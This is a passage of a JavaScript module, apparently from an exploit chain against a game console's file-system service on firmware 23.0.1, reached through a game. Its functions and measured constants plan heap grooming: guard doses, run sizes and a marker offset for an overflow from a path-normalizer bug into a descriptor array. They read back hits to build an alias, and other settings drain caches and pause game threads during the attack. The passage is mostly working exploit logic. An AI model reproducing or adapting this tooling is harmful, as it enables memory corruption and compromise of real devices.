// Controller Y toggles the detailed wave summaries at runtime. Start with them on for a
// measurement run, so a forgotten toggle cannot lose the state lines.
export const VERBOSE_LOGGING = false;

/*
 * Stream the payload's log to `npm run relay` on the PC. The relay is UDP fire-and-forget: if
 * the receiver is absent the payload carries on. `--relay <pc-ip>` on send or persist bakes
 * the address into the payload, so this constant is only the fallback for a hand-built bundle.
 * Empty disables the relay, and the port has to match the receiver's.
 */
export const LOG_RELAY_HOST = "";
export const LOG_RELAY_PORT = 9027;

/*
 * The trigger delay the calibrated build runs with, in nanoseconds. Zero is the settled value:
 * 400 us bought no extra alias, and 2000 us made the guards finish before the trigger, so
 * `no-abort` rejected every arm.
 */
export const DEFAULT_TRIGGER_DELAY_NS = 0;

/**
 * How many class-2 pages the copy wave holds on this attempt.
 *
 * An empty schedule disarms the burst. An entry that is not a positive integer reads as 0
 * instead of falling back to a default: the number sets the geometry, and a silent fallback
 * would move it while the log line still named the armed value.
 *
 * The caller charges or releases the difference (`alignClassPageBursts`), so the schedule
 * names the pages held during the copy phase, not the pages to open.
 */
export function resolveBurstPages(schedule, attemptNumber = 1) {
    const entries = Array.isArray(schedule) ? schedule : [];

    if (!entries.length) {
        return 0;
    }

    const attempt = Math.max(1, attemptNumber || 1);
    const candidate = entries[(attempt - 1) % entries.length];

    return Number.isSafeInteger(candidate) && candidate > 0 ? candidate : 0;
}

/**
 * The aim, derived from the pin cost. A fallback, not a model.
 *
 * The sum 0x1B30 + 0x800 + 0x10 reproduces the calibrated 0x2340 on this build, but it is not
 * causal: the distance follows the class allocator (`d = N*0x1000 + k*0x600 - c*0x330`), while
 * the pin cost is a sum of chunk bytes and the payload piece is a message size.
 *
 * Returns null when either term is unusable, so the caller keeps the configured constant.
 */
export function deriveMarkerOffset(pinCost, slotSize) {
    if (!Number.isSafeInteger(pinCost) || pinCost <= 0) {
        return null;
    }

    if (!Number.isSafeInteger(slotSize) || slotSize <= 0) {
        return null;
    }

    return pinCost + slotSize + 0x10;
}

/*
 * The copy-buffer geometry of one wave, from the decrypted 23.0.1 module.
 *
 * The buffer is the 0x301 path-normalizer scratch, class 42: one page per slab, five chunks of
 * 0x330. The descriptor array is 0x5A0, class 51: 0x600 per chunk. Both come from the same
 * class allocator, whose page heap hands out a free run from the bottom up, so every class-42
 * slab the wave holds before the trigger moves the buffer one page up.
 */
export const COPY_CHUNK_BYTES = 0x330;
export const COPY_CHUNKS_PER_SLAB = 5;
export const PAGE_BYTES = 0x1000;

/*
 * The descriptor array is a 0x5A0 class-51 object: one 0x600 chunk of the same page heap,
 * ten entries of 0x90, three 0x30 ways per entry. A copy step writes 0x42 filler from the
 * buffer up to the marker and the 18-byte header at the marker, so the only question a
 * shot asks is whether that write interval reaches the array (T78.7, T78.8).
 */
export const ARRAY_CHUNK_BYTES = 0x600;
export const HEADER_BYTES = 0x12;

/**
 * Whether a dose can only fill whole pages of the run it lands in.
 *
 * The run below the array is the region the group release creates, and a dose is safe when
 * it carves **one page fewer than the run holds**: the buffer then takes a chunk of the
 * run's last page, so the distance is `0x1000 - chunkIndex * 0x330` whatever the run size
 * is, a larger run only pushes the aim short, and a smaller one cannot hold the dose at all
 * and sends the buffer outside the run. A dose that carves the whole run, or more, leaves
 * the buffer in a page the model does not place, which is why every measured aim above the
 * floor is a bet on the run size.
 */
export function isSafeDose({runPages, guardChunks}) {
    if (!Number.isSafeInteger(runPages) || runPages <= 0 ||
        !Number.isSafeInteger(guardChunks) || guardChunks < 0) {
        return false;
    }

    return Math.floor(guardChunks / COPY_CHUNKS_PER_SLAB) === runPages - 1;
}

/**
 * The marker offset a wave must arm for a given dose, or 0 when the dose cannot fit.
 *
 * `runPages` is the number of free pages in the run below the descriptor array; `guardChunks`
 * is the number of class-42 chunks live when the trigger allocates. Returns the distance from
 * the trigger's buffer to the start of the array, which is exactly the offset the 18-byte
 * header has to land on, and 0 when the slabs the dose needs would leave the run.
 */
export function predictMarkerOffset({runPages, guardChunks, arrayChunk = 0,
    pageBytes = PAGE_BYTES, chunkBytes = COPY_CHUNK_BYTES,
    arrayChunkBytes = ARRAY_CHUNK_BYTES}) {
    if (!Number.isSafeInteger(runPages) || runPages <= 0) {
        return 0;
    }

    if (!Number.isSafeInteger(guardChunks) || guardChunks < 0) {
        return 0;
    }

    if (!Number.isSafeInteger(arrayChunk) || arrayChunk < 0) {
        return 0;
    }

    const perSlab = Math.floor(pageBytes / chunkBytes);
    const carvedPages = Math.floor(guardChunks / perSlab);
    const chunkIndex = guardChunks % perSlab;
    const distance = (runPages - carvedPages) * pageBytes + arrayChunk * arrayChunkBytes -
        chunkIndex * chunkBytes;

    return distance > 0 ? distance : 0;
}

/*
 * Run sizes the calibrated wave has been measured in. The wave cannot read its run size, so a
 * plan may only reason about sizes it has seen and must treat every other reachable size as
 * possible.
 */
export const OBSERVED_RUN_PAGES = [2, 3, 4];

/**
 * Whether a dose aimed at one run stays a harmless miss on every other run the wave reaches.
 *
 * `isSafeDose` only answers "does this dose carve one page fewer than its own run", which is the
 * rung's premise and nothing more. The hole that leaves is real and was measured: a ten-chunk
 * dose aimed at a three-page run carves two pages, so on a two-page run it carves the whole run
 * and the buffer no longer sits below the array at all. The aim then lands past the array and
 * the shot crosses it — a harmless miss is exactly what does *not* happen.
 *
 * A run a dose over-carves, a run whose distance is shorter than the aim, and a run whose slabs
 * leave the free block all disqualify the rung: the plan bets on the run size, so it may not
 * ship a dose that only works for one of them.
 */
export function isShotSafeAcrossRuns({aim, guardChunks, targetRunPages,
    runPageList = OBSERVED_RUN_PAGES, headerBytes = HEADER_BYTES}) {
    if (!Number.isSafeInteger(aim) || aim <= 0) {
        return {ok: false, reason: "no-aim", crossed: []};
    }

    const perSlab = Math.floor(PAGE_BYTES / COPY_CHUNK_BYTES);
    const carvedPages = Math.floor(guardChunks / perSlab);
    const crossed = [];

    for (const runPages of runPageList) {
        if (runPages === targetRunPages) {
            continue;
        }

        if (carvedPages >= runPages) {
            crossed.push(runPages);
            continue;
        }

        const distance = predictMarkerOffset({runPages: runPages, guardChunks: guardChunks});

        if (distance <= 0 || aim + headerBytes > distance) {
            crossed.push(runPages);
        }
    }

    if (crossed.length) {
        return {ok: false, reason: "crosses-run", crossed};
    }

    return {ok: true, reason: null, crossed: []};
}

/**
 * The safe shot for every run size the wave can reach, most likely run first.
 *
 * A rung is a dose whose page count is one below the run it targets (`isSafeDose`), so its
 * aim is the shortest one that dose can produce and every other run size turns the shot
 * into a harmless miss. Among the doses that fit one run, the largest one wins: it leaves
 * the buffer highest in the run, which is the shortest blind write.
 *
 * `unreachable` names the run sizes no launchable dose can shoot safely. That list is the
 * measurement, not a failure: with four rename slots a three-page run has no safe shot, so
 * the wave either changes its composition or keeps betting on the run size.
 */
export function planSafeShots({maxRunPages = 4, maxGuards = 4, preference = null} = {}) {
    const order = Array.isArray(preference) && preference.length
        ? preference : [3, 2, 4, 1].filter(run => run <= maxRunPages);
    const crossRunList = OBSERVED_RUN_PAGES.filter(run => run <= maxRunPages);
    const best = new Map();

    for (let guardCount = 1; guardCount <= maxGuards; guardCount++) {
        const guardChunks = guardCount * 2;
        const runPages = Math.floor(guardChunks / COPY_CHUNKS_PER_SLAB) + 1;

        if (runPages > maxRunPages || !isSafeDose({runPages: runPages, guardChunks: guardChunks})) {
            continue;
        }

        const aim = predictMarkerOffset({runPages: runPages, guardChunks: guardChunks});

        if (!aim) {
            continue;
        }

        if (!isShotSafeAcrossRuns({aim: aim, guardChunks: guardChunks,
            targetRunPages: runPages, runPageList: crossRunList}).ok) {
            continue;
        }

        const previous = best.get(runPages);

        if (previous && previous.aim <= aim) {
            continue;
        }

        best.set(runPages, {runPages: runPages, guardCount: guardCount, guardChunks: guardChunks,
            carvedPages: Math.floor(guardChunks / COPY_CHUNKS_PER_SLAB),
            chunkIndex: guardChunks % COPY_CHUNKS_PER_SLAB, aim: aim});
    }

    const shots = [];
    const unreachable = [];

    for (const runPages of order) {
        const shot = best.get(runPages);

        if (shot) {
            shots.push(shot);
        } else {
            unreachable.push(runPages);
        }
    }

    return {shots: shots, unreachable: unreachable};
}

/*
 * The ladder's dose: all four rename slots, eight class-42 chunks.
 *
 * A smaller dose would carve less, but the wave needs those four slots to keep the gates it
 * reads (the trigger waits on slot 11 and the receive-margin gate reads guard1's span), so the
 * dose is whatever the composition can launch. Eight chunks also happens to be the dose whose
 * one-page case lands *past* the array: d(1) = -0x990, which is 0x3F0 bytes beyond the ten
 * descriptors. A six-chunk dose does not have that property: d(1) = -0x330 puts the buffer
 * inside the array, where the copy damages it while the readback reports a clean miss.
 */
var LADDER_GUARD_COUNT = 4;
/*
 * The ladder stops at the two-page run, so its last rung is 0x1670.
 *
 * The four-page rung (0x2670) is off: it has never aliased on this console, and its crossing
 * against a one-page geometry lands at a way's `+0x20`, the block pointer and length. A rung
 * that cannot hit only spends attempts to reach a write primitive this chain does not need.
 * `planAimLadder` still derives a rung for any run size it is asked about.
 */
var LADDER_MAX_RUN_PAGES = 3;
/*
 * Which rung the first attempt of a run fires.
 *
 * The ladder ships ascending: rung 0 is the shortest aim it can produce (0x670 at eight
 * chunks), rung 1 the calibrated one (0x1670). Starting at 1 skips the short aim. Armed at 0
 * for the N=2 bench (llm/PISTE-AIM-SAFE-N2.md); set it back to 1 for a run meant to hit at the
 * calibrated aim.
 */
var LADDER_START_RUNG = 0;
/*
 * Shorts a rung must read before the ladder climbs. Two is the measured minimum: one transient
 * `N=4` attempt was enough to make a one-short proof cross the array.
 *
 * Six for the burst sweep, one per entry: the aim must not advance while a burst entry is still
 * to be fired. `(B, 0x1670)` crosses at `Z = B+2` where `(B, 0x670)` hits, so a climb after five
 * shorts would fire 0x1670 into a proven `B = 5` run. Six confirmations also put the climb past
 * the production budget (`BURST_PAGE_SCHEDULE`).
 */
var LADDER_CONFIRM_SHORTS = 6;
/*
 * Hold the rung once a hit has been read, even after a short. The hit proves the run size; a
 * later short at the same aim means the layout moved or the attempt was unlucky, and the next
 * rung would be a cross on the proven run. Holding keeps the retry on the proven aim instead.
 * The cost is a stall if the run truly grew: the tested build is three pages, so the retry
 * stays on 0x1670. The ladder still climbs on a short when no rung has hit.
 */
var LADDER_HOLD_AFTER_HIT = true;
/*
 * Stop the run on the readback that proves the rung, instead of spending the remaining attempts
 * on the same aim again.
 *
 * Production never reads it: a hit promotes and the attempt loop returns on `permissionProven`
 * first. It counts as an answer only when the attempt stopped before the address stage; a
 * full-chain hit whose address stage failed is replayed instead (`HIT_REPLAY_ATTEMPTS`).
 */
var LADDER_STOP_AFTER_HIT = true;
/*
 * Attempts that replay the configuration whose shot just aliased, when the address stage that
 * follows it did not qualify a plan.
 *
 * An `aliased` readback proves the shot put its buffer at the array's distance. The address
 * copies then run on the same heap through the same pages (`ALIAS-46` holds the burst for that
 * reason), so a failure there says discovery missed, not that the rung or the burst was wrong.
 * Replaying the proven configuration costs one attempt per sample; moving on would spend the
 * boot on a geometry that has never aliased.
 *
 * One quota per run, so a boot whose address stage never qualifies cannot replay forever. Zero
 * disarms the replay: a hit then moves to the next schedule entry like any other verdict.
 */
var HIT_REPLAY_ATTEMPTS = 2;
/*
 * Re-sweeps the release search may spend when the first sweep found no candidates at all.
 *
 * The blind case (ALIAS-48) is a hit whose 2 MiB window holds no live FS structure. A re-sweep
 * opens a fresh neighbourhood and releases it again: one second, no wave. Its yield is expected
 * to be low, because the second batch mostly recycles the first batch's freed blocks; the log
 * line says whether that recycling is real.
 *
 * The gate is the post-sweep alias probe: a run whose alias died falls straight to the replay
 * decision. Zero disarms it.
 */
var BLIND_RESWEEP_ATTEMPTS = 1;
/*
 * Class-2 pages held while the copy wave runs, one entry per attempt, resolved into
 * `CLASS_PAGE_BURST_PAGES`.
 *
 * The copy buffer sits in the free run below the descriptor array, so the aim depends on how
 * many pages that run holds: 0x670 needs two, and a class-2 page taken out of the run shortens
 * it by exactly one (128 cmd-400 objects charge one page, ALLOC-12 and ALLOC-11). The run size
 * has no client counter, so the schedule is a search starting at zero, the cheapest answer.
 *
 * v3 burst validation (bedrop-port-v3), ascending 0..5: log 20261217-025013 fired the old
 * [0, 1, 2, 2, 2, 2] primary and every entry read short at 0x670 with the dose full and the
 * pages charged (c5 fell 0x11C0 per held page), so the run is wider than two held pages reach,
 * or the held pages do not carve the run under the array at all. The ascending schedule climbs
 * to B=5 and either lands the hit — proving the pages carve and naming the run size at
 * B = Z - 2 — or reads short on every entry, which retires the burst arm's premise for this
 * build.
 *
 *   0  Z = 2   the plain shot, no burst at all
 *   1  Z = 3   one page held
 *   2  Z = 4   two pages held
 *   3  Z = 5   three pages held
 *   4  Z = 6   four pages held
 *   5  Z = 7   five pages held, the top of the schedule
 *
 * Every entry fights with the same aim, 0x670. Each entry is paid for by the full short before
 * it: the hit lands at B = Z - 2 and the over-carve at B = Z - 1, so a page charged past a hit
 * writes above the array where neither the readback nor the canary sees it. The attempt loop
 * enforces that rule (`planNextAttemptConfig`): climb on a full short, with a full dose, never
 * after a hit. Empty disarms the feature.
 */
var BURST_PAGE_SCHEDULE = [0, 1, 2, 3, 4, 5];

/**
 * How many consecutive proven shorts a rung needs before the ladder may climb.
 *
 * The layout drifts between attempts: a single transient `N=4` attempt once triggered a climb to
 * 0x2670 into a returned `N=3` layout, which crossed the array. Requiring two shorts filters that
 * excursion at the cost of one attempt.
 */
export function nextShotStreak({shorts = 0, verdict, needed = 1}) {
    if (verdict !== "short") {
        return {shorts: 0, confirmed: false};
    }

    const next = Math.max(0, Number(shorts) | 0) + 1;
    const target = Math.max(1, Number(needed) | 0);

    return {shorts: next, confirmed: next >= target};
}

/**
 * The aim ladder: one rung per run size, ascending, each fired only after the previous rung's
 * readback proved the write stopped below the array.
 *
 * Rung `k` targets run `k`, so its aim is that run's distance. Firing them in ascending order is
 * what makes each one safe: a total miss at `aim(k-1)` means the distance is larger than that
 * aim, which leaves run `k` as the smallest run still possible, and `aim(k)` is that run's own
 * distance. Nothing is assumed but the measured law, so a wrong guess costs a short write
 * instead of a crossing.
 *
 * A run whose distance is not positive is skipped, not guessed at: the one-page run puts the
 * buffer past the array at eight chunks, where it can neither be hit nor damaged.
 */
export function planAimLadder({guardCount = LADDER_GUARD_COUNT,
    maxRunPages = LADDER_MAX_RUN_PAGES} = {}) {
    const guards = Math.max(0, Number(guardCount) | 0);
    const guardChunks = guards * 2;
    const shots = [];

    for (let runPages = 1; runPages <= maxRunPages; runPages++) {
        const aim = predictMarkerOffset({runPages: runPages, guardChunks: guardChunks});

        if (aim > 0) {
            shots.push({runPages: runPages, guardCount: guards, guardChunks: guardChunks,
                carvedPages: Math.floor(guardChunks / COPY_CHUNKS_PER_SLAB),
                chunkIndex: guardChunks % COPY_CHUNKS_PER_SLAB, aim: aim});
        }
    }

    return shots;
}

/**
 * How many 0x800 messages one path has to span for a given aim.
 *
 * The marker and its header have to fit in the last piece, and the path has to be split
 * over at least two messages: the normalizer bug only fires on a multi-buffer path, so a
 * path that fits in one message never reaches the copy at all.
 */
export function payloadBytesForAim(aim, slotSize = 0x800, minimumPieces = 2) {
    if (!Number.isSafeInteger(aim) || aim <= 0) {
        return 0;
    }

    const required = aim + HEADER_BYTES + 1;
    const pieces = Math.max(minimumPieces, Math.ceil(required / slotSize));

    return pieces * slotSize;
}

/**
 * What the dose actually held when the copy started.
 *
 * A guard owns two 0x330 chunks only while its rename handler runs, so the dose is the number
 * of guards still in flight at the trigger's start. `roleTimings` measures each role's send
 * span against the trigger's start: a guard that starts after it never queued its rename, and
 * a guard that ends before it had already freed its chunks. Both under-deliver the aim without
 * failing any other gate, which is how a ten-chunk wave fired a ten-chunk aim with eight.
 */
export function describeDose({roleTimings, guardLabels, chunksPerGuard = 2}) {
    const labels = Array.isArray(guardLabels) ? guardLabels : [];
    const live = [];
    const late = [];
    const gone = [];
    const unknown = [];

    for (const label of labels) {
        const timing = roleTimings ? roleTimings[label] : null;

        if (!timing || !Number.isFinite(timing.relStartUs) || !Number.isFinite(timing.relEndUs)) {
            unknown.push({label, atUs: null});
            continue;
        }

        /*
         * The same boundary the `shape` gate uses: a guard is live when its send started
         * strictly before the trigger and had not returned. Equal ticks count as late, so the
         * log and the gate can never disagree about the same wave.
         */
        if (timing.relStartUs >= 0) {
            late.push({label, atUs: timing.relStartUs});
        } else if (timing.relEndUs <= 0) {
            gone.push({label, atUs: timing.relEndUs});
        } else {
            live.push(label);
        }
    }

    return {
        guardCount: labels.length,
        liveCount: live.length,
        chunks: live.length * chunksPerGuard,
        expectedChunks: labels.length * chunksPerGuard,
        live, late, gone, unknown
    };
}

/**
 * The slot plan for one safe shot: which roles carry path pieces, which carry a spare
 * one-byte descriptor, and which carry a rename.
 *
 * Guards come from the four rename-capable slots first, then from the path slots the
 * shorter payload no longer needs. The order of `guardRoles` is the priority order, so the
 * borrowed slots (which sit earlier in `workerRoles`) come first and get the shortest
 * delays. Returns null when the aim needs more path slots than exist or the dose needs more
 * rename slots than this composition can free.
 */
export function planShotComposition({guardCount, aim, pathSlots = [2, 3, 4, 5],
    renameSlots = [7, 8, 10, 11], slotSize = 0x800}) {
    const payloadBytes = payloadBytesForAim(aim, slotSize);

    if (!Number.isSafeInteger(guardCount) || guardCount <= 0 || !payloadBytes) {
        return null;
    }

    /*
     * Every rung launches the four rename slots, so the trigger always waits on slot 11 and the
     * receive-margin gate always has a guard1 span to measure. A dose below that count cannot
     * be launched without changing what the gates read, so it is refused here.
     */
    if (guardCount < renameSlots.length) {
        return null;
    }

    const pieces = payloadBytes / slotSize;
    const fragmentCount = pieces - 1;

    if (fragmentCount > pathSlots.length) {
        return null;
    }

    const free = pathSlots.slice(fragmentCount);
    const borrowed = Math.max(0, guardCount - renameSlots.length);

    if (borrowed > free.length) {
        return null;
    }

    const fragmentRoles = pathSlots.slice(0, fragmentCount);
    const borrowedRoles = free.slice(0, borrowed);
    const spareRoles = free.slice(borrowed);
    const guardRoles = borrowedRoles.concat(renameSlots);
    return {payloadBytes: payloadBytes, fragmentRoles: fragmentRoles,
        spareRoles: spareRoles, guardRoles: guardRoles, pieces: pieces};
}

/**
 * What one readback proves about the shot that just ran.
 *
 * `hit` is the alias. `short` is the only miss the plan may climb from: no primed
 * descriptor moved, so the write stopped below the array, which is the proof that the run
 * is at least the one the rung targeted. `cross` and `unreadable` both end the run: the
 * first wrote filler into the array, and the second cannot tell.
 */
export function classifyShotVerdict(readback) {
    const state = readback?.state;
    const miss = readback?.miss;

    if (state === "aliased") {
        return "hit";
    }

    if (state === "original" && miss === "total") {
        return "short";
    }

    if (state === "original" || state === "displaced") {
        return "cross";
    }

    return "unreadable";
}

/**
 * The next action for a shot plan after one readback.
 *
 * Only `short` advances: it is the one verdict that proves the array is intact and the aim
 * was below the distance. `hit` is done and `cross` or `unreadable` stop the session, so no
 * plan can fire a longer aim after a shot that may already have entered the array.
 */
export function advanceShotPlan({shots, index, verdict}) {
    const current = Array.isArray(shots) && Number.isInteger(index) ? shots[index] : null;

    if (!current) {
        return {action: "stop", index: index, reason: "shot-plan-exhausted"};
    }

    if (verdict === "hit") {
        return {action: "done", index: index, shot: current};
    }

    if (verdict !== "short") {
        return {action: "abort", index: index, shot: current, reason: verdict};
    }

    if (index + 1 >= shots.length) {
        return {action: "stop", index: index, shot: current, reason: "no-safe-rung-left"};
    }

    return {action: "advance", index: index + 1, shot: shots[index + 1]};
}

/**
 * The per-attempt schedule index the next attempt reads, and the replays still owed at it.
 *
 * A configuration is the tuple every per-attempt schedule resolves for one index: the burst
 * size, the pin arm, the cache floors, the marker, the warm-up. The attempt number and that
 * index are the same thing until an attempt holds it, which is when the next attempt has to
 * fire the same tuple again.
 *
 * Only a full short advances. Two verdicts hold the index instead:
 *
 * - **a hit**, because the hit lands when the run is exactly the dose: the burst count is the
 *   distance to the over-carve, so the next entry would leave one page for a two-page dose and
 *   write above the array. The configuration that aliased is the one to replay, never to pass.
 * - **anything else** (`unreadable`, `cross`, a short whose copy stopped before its last step,
 *   or a short no wave carried the full dose on), because one held page is a bet on the run size
 *   and only a proof pays for it. The dose clause is the one that matters most: under-delivery
 *   places the buffer farther from the array, so a short fired with three live guards says the
 *   run is big when it only says the dose was small.
 *
 * `replaysLeft` counts the attempts still owed at `configAttempt`, and it is bookkeeping only:
 * the hit holds the index whether or not a replay is owed. When the hit is the one whose address
 * stage failed, the first hold arms `replayLimit` replays; `armed` tells the caller to log it and
 * to grow its attempt budget.
 *
 * Pure: the loop owns the state, so the off-by-one lives here and the host tests replay it.
 */
export function planNextAttemptConfig({configAttempt = 1, replaysLeft = 0,
    hitNeedsReplay = false, replayLimit = 0, verdict = null, copyComplete = true,
    doseProof = true} = {}) {
    const current = Math.max(1, Number(configAttempt) | 0);

    if (verdict === "hit") {
        const owed = Math.max(0, Number(replaysLeft) | 0);

        if (owed > 0) {
            return {configAttempt: current, replaysLeft: owed - 1, armed: false};
        }

        if (hitNeedsReplay === true && Number(replayLimit) > 0) {
            return {configAttempt: current, replaysLeft: Number(replayLimit) | 0, armed: true};
        }

        return {configAttempt: current, replaysLeft: 0, armed: false};
    }

    if (verdict === "short" && copyComplete === true && doseProof === true) {
        return {configAttempt: current + 1, replaysLeft: 0, armed: false};
    }

    return {configAttempt: current, replaysLeft: 0, armed: false};
}

/**
 * Check that the guard list is one the wave can actually launch.
 *
 * The list drives three things at once: which packets carry a rename, which roles wait on the
 * group-release gate, and which one signals the trigger. A role outside the rename slots would
 * lose its own packet, a guard outside `workerRoles` would never run, and a delay list of the
 * wrong length would leave a guard without a delay. Returns `{ok: true}` or
 * `{ok: false, error: "..."}`, so the packet builder can fail the setup step instead of
 * shipping a wave that cannot place its buffer.
 */
export function validateGuardPlan({guardRoles, guardDelays, workerRoles,
    candidateReadInWave, candidateReadRole, fragmentRoles = [2, 3, 4, 5]}) {
    /*
     * A rename slot is any slot whose packet the guard loop owns at build time: the two
     * filler slots, the two guard slots, and whatever path slots the shorter payload frees
     * (configurePayload only writes the roles it is given, so a freed slot keeps its rename).
     */
    const renameSlots = [2, 3, 4, 5, 7, 8, 10, 11];

    if (!Array.isArray(guardRoles) || !guardRoles.length) {
        return {ok: false, error: "guard-roles-empty"};
    }

    if (Array.isArray(fragmentRoles)) {
        for (const role of guardRoles) {
            if (fragmentRoles.indexOf(role) >= 0) {
                return {ok: false, error: "guard-role-owns-path-piece:" + String(role)};
            }
        }
    }

    if (!Array.isArray(guardDelays) || guardDelays.length !== guardRoles.length) {
        return {ok: false, error: "guard-delays-length"};
    }

    if (new Set(guardRoles).size !== guardRoles.length) {
        return {ok: false, error: "guard-role-duplicate"};
    }

    for (let k = 0; k < guardRoles.length; k++) {
        const role = guardRoles[k];

        if (!Number.isInteger(role) || renameSlots.indexOf(role) < 0) {
            return {ok: false, error: "guard-role-not-a-rename-slot:" + String(role)};
        }

        if (!Array.isArray(workerRoles) || workerRoles.indexOf(role) < 0) {
            return {ok: false, error: "guard-role-not-launched:" + String(role)};
        }

        if (k > 0 && !(guardDelays[k] > guardDelays[k - 1])) {
            return {ok: false, error: "guard-delays-not-ascending"};
        }
    }

    if (candidateReadInWave === true && guardRoles.indexOf(candidateReadRole) >= 0) {
        return {ok: false, error: "guard-role-owns-candidate-read:" + String(candidateReadRole)};
    }

    return {ok: true};
}

/**
 * Decide what one pin wave does with the cost it measured, and record that decision in `config`.
 *
 * The configured cost is a prior, not a fact: it belongs to the build, and a wave that measures
 * another one has met a different build rather than a bad wave. The first plausible reading
 * becomes a candidate; the next pin wave has to reproduce it exactly, because two independent
 * releases of the same object agreeing is a measurement and one reading can be a spike from
 * another allocation in the same window.
 *
 * Called only for the wave that creates the pin. Returns `{ok, learned, pending, measured,
 * prior, reference}`, where `ok` answers the `pin-cost` gate and `pending` says a first sample
 * was recorded. Mutating `config` is the whole point, so it is not pure; it needs no console,
 * which is why the rule lives here and not in the wave analysis.
 */
export function learnPinCost(config, measured) {
    const prior = config.PINNING_ALLOCATION_BYTES;
    const plausible = Number.isSafeInteger(measured) && measured > 0 &&
        measured <= config.MAX_PLAUSIBLE_PIN_BYTES;
    const result = {ok: measured === prior, learned: false, pending: false,
        measured: measured, prior: prior, reference: prior};

    if (result.ok || !plausible || config.PINNING_COST_LOCKED === true) {
        return result;
    }

    if (config.PINNING_COST_CANDIDATE === measured) {
        config.PINNING_ALLOCATION_BYTES = measured;
        config.PINNING_COST_LOCKED = true;
        result.ok = true;
        result.learned = true;
        result.reference = measured;

        return result;
    }

    config.PINNING_COST_CANDIDATE = measured;
    result.pending = true;

    return result;
}

/**
 * Build the config object a single attempt runs with. Every value below was
 * measured on firmware 23.0.1 with Civ 7 1.0.0, so another build needs its own
 * measurements before these numbers mean anything.
 */
export function createFspIdentityConfig({shot = null, attempt = 1} = {}) {
    // ----- Constants and configuration -----

    var SLOT_SIZE = 0x800;
    var WAVE_READ_SIZE = 0x10000;    // 64 KiB IStorage::Read per wave
    var DIRTY_FILE_SIZE = 0x700000;  // 7 MiB dirty write (1 MiB headroom under BC save cap)
    /* Blocks one content-cache read covers. Counter 3 moves in these units. */
    var CACHE_BLOCK_BYTES = 0x4000;
    /*
     * Blocks the phases after the conditioning consume before the alias readback: pin 6, the 2
     * blocks between the pin and the candidate, candidate 6, readback baselines 10.
     */
    var CONDITION_PIPELINE_BLOCKS = 24;
    /*
     * Blocks one held storage can carry. Above this the target is unreachable from one handle,
     * and the probe logs the shortfall rather than growing the pool to force it.
     */
    var CONDITION_MAX_BLOCKS_PER_STORAGE = 35;
    /*
     * Fixed part of a read burst through the storage handle: the dose loop charges 5 blocks
     * before the per-read cost, or every target lands 5 blocks low.
     */
    var CONDITION_READ_OVERHEAD_BLOCKS = 5;
    /*
     * The regime gate (PLACE-47): read the buffer-manager level (counter 3) before the attempts;
     * above the target, bounded dirty-write cycles pull it into the band. The band is the
     * corpus's: every production hit reads 0x4000, and no veille-fat boot ever hit above it
     * (ALLOC-84/85). The cycle is one pre-allocated file, one dirty write, one commit, one
     * deferred-return delete -- never held storages, which reach the level and displace the
     * victim instead (PLACE-37). A grown pool can hit above the band, so a cap-exhausted gate
     * still lets the attempts run with the verdict on the log. Zero cycles on a fresh boot.
     *
     * bedrop-port-v3: DISABLED until the S1 counter-3 distribution on MC recalibrates the band.
     * The 0x4000/0x40000 pair above is the Civ7 corpus's; running it unvalidated on MC would
     * drain toward a number no MC boot has earned. The named verdict "regime-gate=off" is the
     * honest log line until then (core.js settings line). REGIME_READFILL_* is unreachable
     * while the gate is off — it rides inside runRegimeGate.
     */
    var REGIME_GATE_ENABLED = false;
    /*
     * The gate reads the level before any attempt runs, so its band is the START family, not
     * the before-alias product: the attempt's own carves consume 0x1c000-0x3c000 between the
     * setup baseline and the alias, which brings a fresh boot's before-alias to 0x4000. Winning
     * production starts span 0x4000..0x4c000; veille-fat states that never hit start at 0x58000
     * and up. The canonical pair is start=0x40000 -> before-alias=0x4000. The target keeps the
     * dominant fresh start an exact no-op, pulls a 0x4c000 boot one cycle down into the
     * canonical family, and leaves the veille ~0x6c000 of monotonic cycles (~28 pages each).
     */
    var REGIME_TARGET_C3 = 0x40000;
    /*
     * Cycle cap: a runaway bound, not a budget -- the loop exits on the band, and the verdict
     * line names a cap that never came down.
     */
    var REGIME_DRAIN_MAX_CYCLES = 8;
    /*
     * Dirty file size per cycle: the same 7 MiB scale as DIRTY_FILE_SIZE, with 1 MiB of
     * headroom under the BC save cap, flushed by its own commit before the next cycle.
     */
    var REGIME_DRAIN_FILE_BYTES = 0x700000;

    /*
     * Save-space guard: the drain's parked files live on the BC save, and the attempts need
     * more than 0xC00000 (measured temporary save data preparation). 16 MiB leaves 4 MiB of
     * margin above that need. Zero-yield cycles return their file immediately and cost nothing.
     */
    var REGIME_DRAIN_SAVE_GUARD_BYTES = 0x1000000;

    /*
     * The read-fill phase, the bulk drain: reading the game's own content storage parks the
     * read content in the buffer manager's cache (region A), the same region the write-park
     * cycles drain, with a ~4.7 GiB budget instead of the save's ~44 usable MiB. The storage
     * closes before the phase returns, so nothing rides through a shot. 96 MiB is the budget:
     * the real testers' distribution culminates at 0x7c000, closed in well under 80 MiB. The
     * write-park battery and the wait stay behind the phase as the closers.
     */
    var REGIME_READFILL_ENABLED = true;
    var REGIME_READFILL_BLOCK_BYTES = 0x28000;
    var REGIME_READFILL_POLL_BYTES = 0x400000;
    var REGIME_READFILL_MAX_BYTES = 0x6000000;
    /*
     * Stop the session on the first readback that puts the marker inside the descriptor array.
     *
     * `original` means the corridor stopped below the array: the heap handed the buffer a lower
     * slab, or a guard was short, and the aim fell short -- harmless, and the ladder can climb
     * from it. `displaced` means the marker landed in the array itself, so the aim was longer
     * than the distance: the copy has already rewritten the array's first `error + 18` bytes,
     * and the next attempt would aim the same longer shot into a corrupted slab.
     */
    var STOP_ON_DISPLACED_READBACK = true;
    /*
     * Pause the game's own threads for the critical phase.
     *
     * The game's FS traffic moves the page heap while the copy waves build the alias, so pausing
     * it takes the reflux out of the equation (PLACE-43). The freeze lands on whatever
     * arrangement the heap is in, so it only helps when applied on arrival.
     *
     * Two failures are known. Applied during a post-drain allocation storm, the freeze hung the
     * console: a send waited on a server path holding a lock owned by the paused thread. A
     * paused thread keeps whatever lock it holds, so the thaw has to run on every exit path.
     *
     * v3 S4: off for the race bench. All three S4 runs paused 24 of 25 game threads and died
     * 50-170 ms later with no thaw -- the frozen screen is the paused threads, and the stall is
     * the payload waiting on a frame promise or a lock a paused thread holds. The bench ran clean
     * without the freeze before it landed here, so the freeze is the variable to isolate: one run
     * without it says whether the wave machinery works on fw 23.0.1. Re-enable once the wave
     * completes and the freeze geometry (which threads, which locks) is understood.
     */
    var FREEZE_GAME_THREADS = false;
    /*
     * Where the freeze is applied.
     *
